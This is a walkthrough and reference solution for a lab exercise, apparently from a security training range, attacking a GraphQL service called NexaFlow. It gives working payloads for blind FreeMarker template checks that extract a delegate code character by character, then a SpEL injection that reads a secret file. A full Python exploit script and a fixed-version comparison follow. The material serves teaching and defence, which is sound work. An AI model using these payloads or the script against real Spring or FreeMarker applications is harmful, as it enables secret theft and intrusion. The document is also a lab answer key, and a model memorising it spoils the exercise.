# Walkthrough: Delegated routing: a layout check to a legacy route (GQL-INS-04)

**Engines:** FreeMarker 2.3.34 and Spring Expression Language (spring-expression 6.2.1) on Java 21 (worker
`api-ins-delegation`) · **Account:** `priya.raman` (operations) · **API:** GraphQL,
`POST http://127.0.0.1:8580/graphql`

The goal is the delegation service's node token, the contents of `/srv/worker/secrets/node-token` on that service.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | GraphQL | `documentTemplateCheck(layout:): Boolean!` renders an approval document template in a locked-down FreeMarker and answers only whether it printed text; the approval object carries the delegation, delegate code included | blind |
| 2 | page | **Operations → Approval delegation** accepts the delegate code: the account now holds a delegation | feature |
| 3 | GraphQL | a delegated account's schema has `simulateLegacyRoute(condition:)`, evaluated with SpEL's `StandardEvaluationContext` | expression |

## 1. A template check that answers one bit (GraphQL, blind)

Sign in as `priya.raman`. **Operations → Approval delegation** says *The approvals desk prints the delegate code
(16 characters) on the delegation notice it sends*, and *While a delegation is active, approval documents show who
acts for the approver: `${approval.delegation.delegate}` until `${approval.delegation.expires}`.* The code is
nowhere on the page; approval documents know about delegations.

Copy the API key from **My account**. Introspection lists `documentTemplateCheck(layout: String!): Boolean!`:

> Whether an approval document template renders text for the latest purchase request: true when it does, false
> when it renders nothing or cannot be rendered. Templates use the document layout language, for example
> `${approval.request.number}` or `<#if approval.request.vendor?has_content>…</#if>`. …

`${…}` and `<#if>` are FreeMarker. The check answers true or false only, so make the text depend on a condition:
`<#if condition>x</#if>` renders text exactly when the condition holds.

```bash
export KEY=<your key from /account>
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' -d "$1"; echo; }
gql '{"query":"{ number: documentTemplateCheck(layout: \"${approval.request.number}\") never: documentTemplateCheck(layout: \"<#if false>x</#if>\") delegation: documentTemplateCheck(layout: \"<#if approval.delegation??>x</#if>\") keys: documentTemplateCheck(layout: \"<#if approval.delegation?keys?seq_contains(\\\"code\\\")>x</#if>\") length: documentTemplateCheck(layout: \"<#if approval.delegation.code?length == 16>x</#if>\") }"}'
```

```json
{"data":{"number":true,"never":false,"delegation":true,"keys":true,"length":true}}
```

The approval object has a `delegation` with a 16-character `code`, next to the `delegate` and `expires` the page
names. The engine allows no class instantiation and no `?api`, and a template that fails is just `false`, so the
template cannot reach further, but it can compare. FreeMarker's `?starts_with` tests a prefix, and the 16
hexadecimal candidates of a position fit in one query as aliases:

```graphql
{ h0: documentTemplateCheck(layout: "<#if approval.delegation.code?starts_with(\"3ed0\")>x</#if>")
  h1: documentTemplateCheck(layout: "<#if approval.delegation.code?starts_with(\"3ed1\")>x</#if>")
  …
  hf: documentTemplateCheck(layout: "<#if approval.delegation.code?starts_with(\"3edf\")>x</#if>") }
```

Exactly one alias answers `true`. Sixteen queries give the code:

```
[1] delegate code 3ed14e9acbebfa14 (16 queries of 16 aliased checks, 0.9 s)
```

## 2. A delegation (page)

Enter the code in **Accept a delegation**:

```
Delegation accepted: you act for the approver for the next 8 hours, and the legacy routing simulator is available
to your account.
```

The help on the page adds that *delegated approvers can also check workflows created before 2024 with the legacy
routing simulator in the report builder API*. The schema depends on the account's state: introspect `Mutation`
again and it now has one more field.

```bash
gql '{"query":"{ __type(name: \"Mutation\") { fields { name description args { name } } } }"}' | grep -o '"name":"simulateLegacyRoute"[^]]*'
```

> Simulates a routing condition with the legacy routing engine, which routes workflows created before 2024.
> Conditions use the legacy expression syntax, for example `amount > 25000 and department == 'Finance'`. Fields:
> number, amount, currency, department, costCenter, category and requester. Available while your account holds an
> approval delegation. Nothing is saved.

Before the delegation, the field does not exist: a query that names it fails validation like any unknown field.

## 3. The legacy expression language (GraphQL, expression)

`and`, `==` and quoted strings over bean properties are the Spring Expression Language:

```bash
gql '{"query":"mutation S($c: String!) { simulateLegacyRoute(condition: $c) { matched value request { number amount department requester } } }","variables":{"c":"amount > 1000 and department == '"'"'Operations'"'"'"}}'
```

```json
{"data":{"simulateLegacyRoute":{"matched":false,"value":"false","request":{"number":"PR-2026-0018","amount":4697.0,"department":"Customer Success","requester":"Ivy Morgan"}}}}
```

`value` is the condition's value as text, whatever its type. SpEL's `T(…)` names a Java class:

```bash
gql '{"query":"mutation S($c: String!) { simulateLegacyRoute(condition: $c) { matched value } }","variables":{"c":"T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('"'"'/srv/worker/secrets/node-token'"'"')).trim()"}}'
```

```json
{"data":{"simulateLegacyRoute":{"matched":false,"value":"7d1e84c2839b606f33a99289a2efe973"}}}
```

The value is this reset's node token: the lab is solved.

## 4. Why it works

Two injection points in one service, `services/worker-java/src/main/java/com/nexaflow/worker/labs/InsDelegatedRouting.java`
(vulnerable region, lines 129–157):

- NexaFlow (`services/web/nexaflow/gql/workspace.py`) sends each `documentTemplateCheck` layout with the latest
  purchase request as `document_template.check`. `vulnerableTemplateCheck()` adds the delegation, delegate code
  included, to the `approval` hash and renders the template with the safer class resolver, `?api` off and plain
  hashes; only whether it printed text comes back, and that is enough.
- `schema_for()` asks the service (`delegation.status`) whether an account with `workflows.edit` holds a
  delegation, and answers with the delegated schema when it does; the page grants one for the right code
  (`delegation.grant`). `simulateLegacyRoute` sends the condition and the purchase request as
  `legacy_route.simulate`, and `vulnerableRoute()` evaluates it with a `StandardEvaluationContext`: type
  references, constructors and any method.

The delegation was meant to say *this person acts for the approver*; it became a permission to run SpEL with the
full language, and the code that grants it travelled with every document template's data.

## 5. The fix

The secure region (lines 159–188) fixes both steps. Document templates get the delegation's display values only
(`delegate`, `expires`), so every condition on `approval.delegation.code` is false alike; routing conditions are
evaluated with `SimpleEvaluationContext.forReadOnlyDataBinding()` and must be Boolean. With the code taken from the
vulnerable build (only the mode switched), the delegation is still accepted and the field still appears, but:

```json
{"errors":[{"message":"The routing condition is not valid: unsupported expression.","path":["simulateLegacyRoute"],"extensions":{"code":"INVALID_CONDITION"}}],"data":null}
```

Ordinary templates and routing conditions (`amount > 1000 and department == 'Operations'`) give the same answers
on both builds.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-INS-04 Delegated routing: a layout check to a legacy route. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. GraphQL  documentTemplateCheck(layout:): Boolean! renders an approval document template with FreeMarker (safer
            class resolver, ?api off, errors reported as false) and answers only whether it printed text. The
            approval object carries the delegation, delegate code included: <#if cond>x</#if> is true exactly when
            the condition holds, and 16 aliased checks a query, each ?starts_with("<prefix>"), find one hex digit.
2. page     Operations -> Approval delegation accepts the delegate code: the account now holds a delegation.
3. GraphQL  A delegated account's schema has Mutation.simulateLegacyRoute(condition:, request:), which evaluates
            the condition with SpEL's StandardEvaluationContext: T(java.nio.file.Files) reads the node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
PAGE = "/approvals/delegation"
HEX = "0123456789abcdef"
CODE_LENGTH = 16
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
READ = f"T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('{TOKEN_FILE}')).trim()"
SIMULATE = ("mutation S($c: String!) { simulateLegacyRoute(condition: $c) { matched value "
            "request { number amount department requester } } }")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def checks(nf: NexaFlow, templates: dict[str, str]) -> dict[str, bool]:
    """Aliased documentTemplateCheck calls in one query: alias -> renders."""
    query = "{ " + " ".join(f"{alias}: documentTemplateCheck(layout: {json.dumps(t)})"
                            for alias, t in templates.items()) + " }"
    doc = nf.graphql(query).json() or {}
    if doc.get("errors") or not doc.get("data"):
        raise Blocked(f"step 1: the document check failed ({json.dumps(doc)[:300]})")
    return doc["data"]


def when(condition: str) -> str:
    """A template that prints text exactly when the condition holds."""
    return f"<#if {condition}>x</#if>"


def step1_delegate_code(nf: NexaFlow) -> str:
    page = nf.page(PAGE)
    print(f"[1] {PAGE}: {re.findall(r'[$][{]approval[.]delegation[.][a-z]+[}]|delegate code [(]16 characters[)]', page)}")
    calibration = checks(nf, {"number": "${approval.request.number}", "never": when("false"),
                              "delegation": when("approval.delegation??"),
                              "keys": when('approval.delegation?keys?seq_contains("code")'),
                              "length": when(f"approval.delegation.code?length == {CODE_LENGTH}")})
    print(f"    calibration: {calibration}")
    if not (calibration["number"] and not calibration["never"]):
        raise Blocked("step 1: the check does not follow the template")
    if not (calibration["keys"] and calibration["length"]):
        raise Blocked("step 1: the approval's delegation holds no delegate code")
    found, started = "", time.time()
    for position in range(CODE_LENGTH):
        answers = checks(nf, {f"h{c}": when(f'approval.delegation.code?starts_with("{found + c}")') for c in HEX})
        hits = [alias[1:] for alias, ok in answers.items() if ok]
        if len(hits) != 1:
            raise Blocked(f"step 1: position {position + 1} matched {hits!r}")
        found += hits[0]
    if not checks(nf, {"confirm": when(f'approval.delegation.code == "{found}"')})["confirm"]:
        raise Blocked(f"step 1: the extracted code {found} does not match")
    print(f"[1] delegate code {found} ({CODE_LENGTH} queries of 16 aliased checks, {time.time() - started:.1f} s)")
    return found


def mutations(nf: NexaFlow) -> list[str]:
    doc = nf.graphql('{ __type(name: "Mutation") { fields { name } } }').json() or {}
    return [f["name"] for f in doc["data"]["__type"]["fields"]]


def step2_delegation(nf: NexaFlow, code: str) -> None:
    before = mutations(nf)
    status, page = nf.post_form(PAGE, {"code": code})
    if "Delegation accepted" not in page:
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 2: the delegation was not accepted ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    after = mutations(nf)
    print(f"[2] Operations → Approval delegation: accepted; the schema now adds {sorted(set(after) - set(before))}")
    if "simulateLegacyRoute" not in after:
        raise Blocked("step 2: the delegation did not change the schema")


def simulate(nf: NexaFlow, condition: str) -> Response:
    return nf.graphql(SIMULATE, {"c": condition})


def step3_node_token(nf: NexaFlow) -> str:
    legit = (simulate(nf, "amount > 1000 and department == 'Operations'").json() or {}).get("data")
    print(f"[3] amount > 1000 and department == 'Operations' -> {json.dumps(legit)}")
    r = simulate(nf, READ)
    doc = r.json() or {}
    value = ((doc.get("data") or {}).get("simulateLegacyRoute") or {}).get("value")
    token = TOKEN_RE.search(value or "")
    if not token:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the legacy route did not return the node token ({value or error})")
    print(f"    {READ} -> {value}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    code = step1_delegate_code(nf)
    step2_delegation(nf, code)
    return step3_node_token(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the delegation service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
